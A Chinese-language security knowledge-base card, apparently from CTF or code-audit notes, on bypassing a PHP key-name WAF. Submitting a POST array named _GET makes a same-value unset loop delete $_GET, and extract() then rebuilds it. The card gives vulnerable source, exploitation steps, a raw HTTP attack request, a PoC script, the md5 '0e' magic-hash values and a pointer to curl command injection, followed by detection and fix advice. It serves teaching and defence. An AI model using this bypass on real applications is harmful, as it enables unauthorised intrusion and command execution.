---
id: web-php-var-overwrite-post-get-key-unset-extract-superglobal-waf-bypass
title: PHP 同值 unset 循环 + extract 重建 $_GET 超全局绕过按参数键名匹配的 waf：POST 提交 _GET[...] 数组触发代码自带 unset，waf($_GET) 被跳过
type: scenario
domain: web
path: web/php
technique: php-extract-post-get-superglobal-rebuild-waf-bypass
tags:
- php
- variable-overwrite
- extract
- superglobal
- waf-bypass
- code-audit
- type-juggling
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:34:15+08:00'
  notes: 已对照原文与截图核对：index.php 中 waf 按 preg_match('/flag/i',) 查键、foreach(_POST/_GET/_COOKIE) 同值 unset 循环、if() waf() 与 extract(/, EXTR_SKIP) 顺序均与原图一致；POST _GET[...] 与 GET 全等触发 unset 后 extract 重建的链路成立，QNKCDZO/s878926199a 0e 魔数来自原文；本卡无 cve 字段（已 validate 通过），无 affected_versions。
url: /docs/web/php/web-php-var-overwrite-post-get-key-unset-extract-superglobal-waf-bypass/
draft: false
kb_aliases:
- POST _GET 键绕过 waf
- extract 重建 $_GET
- 同值 unset 超全局
- EXTR_SKIP 重建超全局
- 变量覆盖绕 WAF
- _GET 数组参数绕 waf
---

## 一句话结论

入口代码先跑一段「同值即 unset」的循环（遍历 `_POST/_GET/_COOKIE`，`if(isset($$__k) && $$__k == $__v) unset($$__k)`），再对存在的超全局各调 `waf()`（`preg_match('/flag/i', $key)` 按键名拦），最后 `extract($_POST, EXTR_SKIP)` / `extract($_GET, EXTR_SKIP)`。攻击者让 GET 正常带 `flag=...&other=...&url=...`，同时在 POST 用数组语法带**同名同值**的 `_GET[flag]=...&_GET[other]=...&_GET[url]=...`：POST 的 `_GET` 数组与 `$_GET` 全等 → 循环把 `$_GET` 整个 unset → `waf($_GET)` 因 `$_GET` 不存在被跳过、`waf($_POST)` 只检查顶层键 `_GET`（不含 flag）→ `extract($_POST)` 把 `_GET` 重新注册为超全局数组（含 flag 键）→ 业务读到 WAF 从未检查过的参数。

## 原理

- 入口代码结构（原文 index.php）：

```php
function waf($a){
    foreach($a as $key => $value)
        if(preg_match('/flag/i', $key)) exit('are you a hacker');
}
foreach(array('_POST','_GET','_COOKIE') as $__R) {
    if($$__R) {
        foreach($$__R as $__k => $__v) {
            if(isset($$__k) && $$__k == $__v) unset($$__k);
        }
    }
}
if($_POST)   { waf($_POST);   }
if($_GET)    { waf($_GET);    }
if($_COOKIE) { waf($_COOKIE); }
if($_POST) extract($_POST, EXTR_SKIP);
if($_GET)  extract($_GET,  EXTR_SKIP);
if(isset($_GET['flag'])){
    if($_GET['flag'] === $_GET['other']) exit('error');
    if(md5($_GET['flag']) == md5($_GET['other'])){
        $url = $_GET['url'];
        // 校验 scheme 为 http/https 后拼入 system("curl ".$url) 等
    }
}
```

- **变量变量语义**：`$__R` 依次为 `_POST`/`_GET`/`_COOKIE`，`$$__R` 即同名超全局数组。参数名用数组语法 `_GET[flag]=x` 时，PHP 把它解析为 `$_POST['_GET']['flag'] = 'x'`，所以对 POST 这一轮，`$__k` 是 `_GET`、`$__v` 是数组 `['flag'=>..., 'other'=>..., 'url'=>...]`。
- **同值 unset**：`isset($$__k)` 即 `isset($_GET)`；`$$__k == $__v` 是 `$_GET == $_POST['_GET']`。两个数组键值完全一致时相等 → `unset($$__k)` 把 `$_GET` 超全局整个删掉。
- **WAF 被跳过**：`if($_GET) waf($_GET)` 现在为假（$_GET 已不存在），不检查；`waf($_POST)` 只遍历 POST 的顶层键——键名是 `_GET`，`preg_match('/flag/i','_GET')` 不匹配，放行。WAF 不递归看数组内层键。
- **extract 重建**：`extract($_POST, EXTR_SKIP)` 把键 `_GET` 注册成变量 `$_GET` = POST 给的数组；EXTR_SKIP 只跳过「已存在」的变量，此时 `$_GET` 刚被 unset，因此会新建。随后 `extract($_GET, EXTR_SKIP)` 再把 `flag`/`other`/`url` 注册成普通变量（业务随后读 `$_GET[...]` 也全来自攻击者数组）。
- **为什么成立**：`extract()` 默认会把数组键注册进当前符号表，超全局名也在其中；代码「先删后建」的顺序给了攻击者重建 `$_GET` 的机会；WAF 的调用带「超全局存在」条件且只按顶层键匹配，被 unset 循环恰好利用。

## 触发条件

- 代码存在「同值 unset 循环 + 对 $_POST/$_GET/$_COOKIE 调按顶层键匹配的 waf() + extract($_POST/$_GET, EXTR_SKIP)」的组合；
- waf() 调用被 `if($_GET)` 之类的存在性判断包裹（或 waf 根本不递归）；
- 攻击者能用数组语法提交参数名 `_GET[...]`（POST/GET 均可）；
- 业务逻辑最终从 `$_GET[...]` 取被 WAF 保护的参数。

## 利用步骤

1. 审计入口：找 unset 循环、waf() 调用顺序、extract() 语句、业务取值来源。
2. GET 正常带上业务参数 `flag=QNKCDZO&other=s878926199a&url=...`（`flag` 是 WAF 想拦的键）。
3. POST 用数组语法提交完全相同的副本：`_GET[flag]=QNKCDZO&_GET[other]=s878926199a&_GET[url]=...`（值必须逐字节等于 GET，数组 `==` 才成立）。
4. 请求到达：循环比较 `$_GET == $_POST['_GET']` 成立 → `unset($_GET)` → `waf($_GET)` 跳过、`waf($_POST)` 顶层键 `_GET` 放行 → `extract($_POST)` 重建 `$_GET` → 业务取到攻击者数组。
5. 之后接业务链：本例用 `md5($_GET['flag']) == md5($_GET['other'])` 的两个 0e 魔数（`QNKCDZO` / `s878926199a`）过弱比较，再用 `url` 做 curl 命令注入。

HTTP 报文（POST 参数记得 URL 编码）：

```http
POST /index.php?flag=QNKCDZO&other=s878926199a&url=http%3A%2F%2Fexample.com%2F HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

_GET%5Bflag%5D=QNKCDZO&_GET%5Bother%5D=s878926199a&_GET%5Burl%5D=http%3A%2F%2Fexample.com%2F
```

（原文 url 值处为 curl 选项注入载荷，见关联卡；`other` 是对原题参数名的中性改写。）

## PoC

```php
<?php
// 机制的最小复现：GET 与 POST['_GET'] 同值 → $_GET 被 unset → waf($_GET) 被跳过 → extract 重建
$_GET  = ['flag' => 'QNKCDZO', 'other' => 's878926199a'];
$_POST = ['_GET' => ['flag' => 'QNKCDZO', 'other' => 's878926199a']];
foreach (array('_POST', '_GET', '_COOKIE') as $__R) {
    if ($$__R) {
        foreach ($$__R as $__k => $__v) {
            if (isset($$__k) && $$__k == $__v) unset($$__k);
        }
    }
}
var_dump(isset($_GET));          // false：$_GET 已被删
extract($_POST, EXTR_SKIP);
var_dump($_GET['flag']);         // string(7) "QNKCDZO"：被 extract 重建，绕过了 waf($_GET)
```

## 变体与关联

- [[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]：同族「超全局名作参数键」的变量覆盖（老式 CMS 的 `${$k}` 注册循环 + 黑名单绕过）；本卡机制是「同值 unset 循环 + extract 重建」，触发点不同。
- [[ctf-web-parse-str-varcov-md5-0e-loose-compare]]：后续 md5 0e 弱比较链（`QNKCDZO` / `s878926199a` 同源）。
- [[web-php-rce-escapeshellarg-escapeshellcmd-quote-break-curl-option-injection]]：同一入口后续的 curl 命令注入（原文同一题的后半段）。
- 变体：`_POST[flag]=...` 同样可让循环删掉 `$_POST`（第一轮 `$__R='_POST'` 时 `$_POST == $_POST['_POST']` 需自相等，注意构造）；对 `_COOKIE`/`_REQUEST` 同理。
- 边界：WAF 若递归检查数组键/值、在 extract 之后调用、或不带 `if($_GET)` 存在性条件，则绕过失效；`extract` 需为 `EXTR_SKIP`/`EXTR_OVERWRITE` 且 `$_GET` 确实已不存在。

## 检测与防御

- 修复：不要对请求数组调用 `extract()`（尤其 EXTR_OVERWRITE/EXTR_SKIP）；WAF 检查不要挂在「超全局存在」条件上，且应递归检查数组键与值；黑名单应匹配 `_GET`/`_POST` 等超全局名作为键名的情况。
- 检测：同一请求里 GET 参数与 POST 数组键 `_GET[...]`（或 `_POST[...]`）同时出现且值一致，是高度可疑的特征；在 WAF 日志里对参数名含 `_GET[`、`_POST[`、`_COOKIE[` 的请求告警。
- 审计关键词：`foreach(array('_POST'`、`unset($$`、`extract($_POST`、`extract($_GET` 的组合。
